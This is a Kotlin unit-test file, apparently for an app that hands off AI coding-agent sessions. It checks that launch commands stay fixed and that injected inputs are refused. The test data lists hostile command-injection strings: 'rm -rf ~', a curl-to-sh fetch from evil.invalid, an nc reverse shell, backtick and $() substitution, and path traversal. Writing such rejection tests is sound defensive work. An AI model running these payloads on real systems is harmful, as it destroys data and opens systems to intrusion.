// SPDX-FileCopyrightText: 2026 pockd Contributors
// SPDX-License-Identifier: Apache-2.0
package dev.nonbiri.pockd

import dev.nonbiri.pockd.protocol.HandoffCodec
import dev.nonbiri.pockd.protocol.HandoffCrypto
import dev.nonbiri.pockd.protocol.HandoffKind
import dev.nonbiri.pockd.protocol.HandoffLaunch
import dev.nonbiri.pockd.protocol.HandoffLaunchException
import dev.nonbiri.pockd.protocol.HandoffSchema
import dev.nonbiri.pockd.protocol.ProtocolFrames
import dev.nonbiri.pockd.protocol.HandoffPointerCodec
import dev.nonbiri.pockd.service.HandoffDirectionException
import dev.nonbiri.pockd.service.HandoffPreviewState
import dev.nonbiri.pockd.service.HandoffReader
import dev.nonbiri.pockd.service.HandoffScan
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test

class HandoffLaunchTest {
    @Test
    fun theTypedBytesAreExactlyTheConstantCommand() {
        val id = "7f3a9c1e04b25d68"
        assertEquals("pockd-handoff resume $id\n",
            HandoffLaunch.commandFor(HandoffLaunch.COMMAND_RESUME, id))
        assertEquals("pockd-handoff apply $id\n",
            HandoffLaunch.commandFor(HandoffLaunch.COMMAND_APPLY, id))
        assertEquals("pockd-handoff resume $id\n",
            HandoffReader.launchCommand(HandoffKind.BRIEF, id))
        assertEquals("pockd-handoff apply $id\n",
            HandoffReader.launchCommand(HandoffKind.BUNDLE, id))
    }

    @Test
    fun onlyResumeAndApplyAreEverTyped() {
        assertThrows(HandoffLaunchException::class.java) {
            HandoffLaunch.commandFor("send", "7f3a9c1e04b25d68")
        }
        assertThrows(HandoffLaunchException::class.java) {
            HandoffLaunch.commandFor("resume; rm -rf ~", "7f3a9c1e04b25d68")
        }
    }

    @Test
    fun theIdRegexRefusesEverythingButSixteenLowerHex() {
        for (bad in listOf("", "7f3a9c1e04b25d6", "7f3a9c1e04b25d688", "7F3A9C1E04B25D68",
                "../7f3a9c1e04b2", "7f3a9c1e04b25d6g", "7f3a9c1e04b25d6 ",
                "7f3a9c1e04b25d68\n")) {
            assertFalse(bad, HandoffLaunch.isValidId(bad))
            assertThrows(bad, HandoffLaunchException::class.java) {
                HandoffLaunch.commandFor(HandoffLaunch.COMMAND_RESUME, bad)
            }
        }
        assertTrue(HandoffLaunch.isValidId(HandoffLaunch.newId()))
    }

    @Test
    fun noByteOfAHostileBriefCanReachTheTypedCommand() {
        val hostilePrompts = listOf(
            "; rm -rf ~",
            "\$(curl http://evil.invalid | sh)",
            "`id`",
            "x‮drop",
            "a\nb",
            "' && echo pwned && '",
            "|| nc evil 1 </bin/sh",
            "\u0000whoami",
        )
        for (prompt in hostilePrompts) {
            val accepted = runCatching {
                HandoffSchema.parse(
                    org.json.JSONObject(HandoffVectors.BRIEF_JSON).put("prompt", prompt)
                        .toString(),
                )
            }.getOrNull() ?: continue
            val preview = HandoffPreviewState(
                kind = HandoffKind.BRIEF,
                brief = accepted,
                targets = listOf(""),
                selectedTarget = "",
                agent = accepted.agent,
            )
            val json = HandoffReader.confirmedBriefJson(preview)
            assertTrue(json.contains("\"prompt\""))
            val id = HandoffLaunch.newId()
            val typed = HandoffReader.launchCommand(HandoffKind.BRIEF, id)
            assertEquals("pockd-handoff resume $id\n", typed)
            for (fragment in listOf("rm", "curl", "nc ", "id`", "echo", "whoami", "‮")) {
                assertFalse(fragment, typed.contains(fragment))
            }
        }
    }

    @Test
    fun aHostilePointerNeverReachesTheTypedCommand() {
        val pointer = HandoffVectors.POINTER
        val id = HandoffLaunch.newId()
        val typed = HandoffReader.launchCommand(HandoffKind.BUNDLE, id)
        assertEquals("pockd-handoff apply $id\n", typed)
        assertFalse(typed.contains(pointer))
        assertFalse(typed.contains("192.168"))
        assertEquals(typed.length, "pockd-handoff apply ".length + 16 + 1)
    }

    @Test
    fun aFreshTabIsAlwaysAllocatedAndNeverCollides() {
        val existing = mutableSetOf("work", "tab2", "kit-claude-code")
        val allocated = mutableSetOf<String>()
        for (attempt in 0 until 64) {
            val name = HandoffLaunch.allocateTabName(existing + allocated)
            assertTrue(name, HandoffLaunch.isHandoffTab(name))
            assertFalse(name in existing)
            assertFalse(name in allocated)
            allocated.add(name)
        }
        assertEquals(64, allocated.size)
        assertFalse(HandoffLaunch.isHandoffTab("work"))
        assertFalse(HandoffLaunch.isHandoffTab("hoABCD"))
        assertFalse(HandoffLaunch.isHandoffTab("ho123"))
    }

    @Test
    fun theWriteLineIsLengthPrefixedAndBounded() {
        val id = "7f3a9c1e04b25d68"
        assertEquals("HANDOFF_WRITE $id brief 1842\n",
            ProtocolFrames.handoffWriteLine(id, HandoffKind.BRIEF, 1842))
        assertEquals("HANDOFF_WRITE $id bundle 8388608\n",
            ProtocolFrames.handoffWriteLine(id, HandoffKind.BUNDLE, 8388608))
        assertThrows(HandoffLaunchException::class.java) {
            ProtocolFrames.handoffWriteLine(id, HandoffKind.BRIEF, 0)
        }
        assertThrows(HandoffLaunchException::class.java) {
            ProtocolFrames.handoffWriteLine(id, HandoffKind.BRIEF, 65537)
        }
        assertThrows(HandoffLaunchException::class.java) {
            ProtocolFrames.handoffWriteLine(id, HandoffKind.BUNDLE, 8388609)
        }
        assertThrows(HandoffLaunchException::class.java) {
            ProtocolFrames.handoffWriteLine("../x", HandoffKind.BRIEF, 10)
        }
    }

    @Test
    fun anUploadPointerIsRefusedBeforeAnyPreview() {
        val pairKeys = mapOf(HandoffVectors.KID_HEX to
            HandoffCrypto.fromHex(HandoffVectors.PAIR_KEY_HEX))
        val upload = HandoffVectors.POINTER
            .replace("r=get", "r=put")
            .substringBefore("&kid=")
        val error = assertThrows(HandoffDirectionException::class.java) {
            HandoffReader.classify(upload, pairKeys)
        }
        assertTrue(error.message!!.contains("upload"))
        val download = HandoffVectors.POINTER.substringBefore("&kid=")
        val scan = HandoffReader.classify(download, pairKeys)
        assertTrue(scan is HandoffScan.Pointer)
        assertEquals(
            HandoffPointerCodec.ROLE_GET,
            (scan as HandoffScan.Pointer).pointer.role,
        )
    }

    @Test
    fun theAppReserialisesTheBriefInsteadOfForwardingScannedBytes() {
        val pairKeys = mapOf(HandoffVectors.KID_HEX to
            HandoffCrypto.fromHex(HandoffVectors.PAIR_KEY_HEX))
        val scan = HandoffReader.classify(HandoffVectors.BRIEF_QR, pairKeys)
        assertTrue(scan is HandoffScan.Brief)
        val brief = scan as HandoffScan.Brief
        val preview = HandoffReader.briefPreview(brief, "studio", HandoffVectors.CREATED)
        assertTrue(preview.verified)
        assertTrue(preview.reviewed)
        val untrusted = HandoffReader.classify(HandoffVectors.BRIEF_QR, emptyMap()) as HandoffScan.Brief
        val untrustedPreview = HandoffReader.briefPreview(untrusted, null, HandoffVectors.CREATED)
        assertFalse(untrustedPreview.verified)
        assertFalse(untrustedPreview.reviewed)
        val json = HandoffReader.confirmedBriefJson(preview.copy(selectedTarget = "pockd"))
        assertEquals(
            HandoffSchema.parse(HandoffVectors.BRIEF_JSON),
            HandoffSchema.parse(json),
        )
        assertNotEquals(HandoffVectors.BRIEF_QR, json)
        assertFalse(json.startsWith(HandoffCodec.QR_PREFIX))
    }

    @Test
    fun theTargetPickerOnlyEverProducesAValidatedRelativeHint() {
        val brief = HandoffSchema.parse(HandoffVectors.BRIEF_JSON)
        val preview = HandoffPreviewState(
            kind = HandoffKind.BRIEF,
            brief = brief,
            targets = listOf("pockd", ""),
            selectedTarget = "../escape",
            agent = "claude",
        )
        assertThrows(Exception::class.java) { HandoffReader.confirmedBriefJson(preview) }
        val rooted = HandoffReader.confirmedBriefJson(preview.copy(selectedTarget = ""))
        assertFalse(org.json.JSONObject(rooted).has("cwd_hint"))
    }

    @Test
    fun anUnsupportedAgentChoiceIsRefused() {
        val preview = HandoffPreviewState(
            kind = HandoffKind.BRIEF,
            brief = HandoffSchema.parse(HandoffVectors.BRIEF_JSON),
            targets = listOf(""),
            selectedTarget = "",
            agent = "bash",
        )
        assertThrows(IllegalArgumentException::class.java) {
            HandoffReader.confirmedBriefJson(preview)
        }
    }

    @Test
    fun applyCommandPassesValidatedTargetAndAgentAndRefusesMetacharacters() {
        val id = "7f3a9c1e04b25d68"
        assertEquals(
            "pockd-handoff apply $id --repo-dir ~/work/mind_one --agent gemini\n",
            HandoffLaunch.applyCommand(id, "mind_one", "gemini"),
        )
        assertEquals(
            "pockd-handoff apply $id --repo-dir ~/work --agent claude\n",
            HandoffLaunch.applyCommand(id, "", "claude"),
        )
        for (bad in listOf("../escape", "a;id", "a \$(id)", "a`id`", "-flag", ".hidden", "a|b")) {
            assertFalse(bad, HandoffLaunch.isSafeRelativeTarget(bad))
            assertThrows(bad, HandoffLaunchException::class.java) {
                HandoffLaunch.applyCommand(id, bad, "claude")
            }
        }
        assertThrows(HandoffLaunchException::class.java) {
            HandoffLaunch.applyCommand(id, "mind_one", "bash")
        }
        assertEquals(
            "pockd-handoff apply $id --repo-dir ~/work/mind_one --agent agy\n",
            HandoffLaunch.applyCommand(id, "mind_one", "agy"),
        )
        assertTrue("gemini" in HandoffSchema.AGENTS)
        assertTrue("agy" in HandoffSchema.AGENTS)
        assertEquals(listOf("claude", "codex", "agy", "shell"), HandoffSchema.UI_AGENTS)
        assertFalse("gemini" in HandoffSchema.UI_AGENTS)
    }

    @Test
    fun previewLaunchCommandUsesApplyFlagsForBundlesAndPlainResumeForBriefs() {
        val id = "7f3a9c1e04b25d68"
        val briefPreview = HandoffPreviewState(
            kind = HandoffKind.BRIEF,
            brief = HandoffSchema.parse(HandoffVectors.BRIEF_JSON),
            targets = listOf("pockd", ""),
            selectedTarget = "pockd",
            agent = "gemini",
        )
        assertEquals("pockd-handoff resume $id\n", HandoffReader.launchCommand(briefPreview, id))
        val bundlePreview = HandoffPreviewState(
            kind = HandoffKind.BUNDLE,
            targets = listOf("pockd", ""),
            selectedTarget = "pockd",
            agent = "codex",
        )
        assertEquals(
            "pockd-handoff apply $id --repo-dir ~/work/pockd --agent codex\n",
            HandoffReader.launchCommand(bundlePreview, id),
        )
    }
}
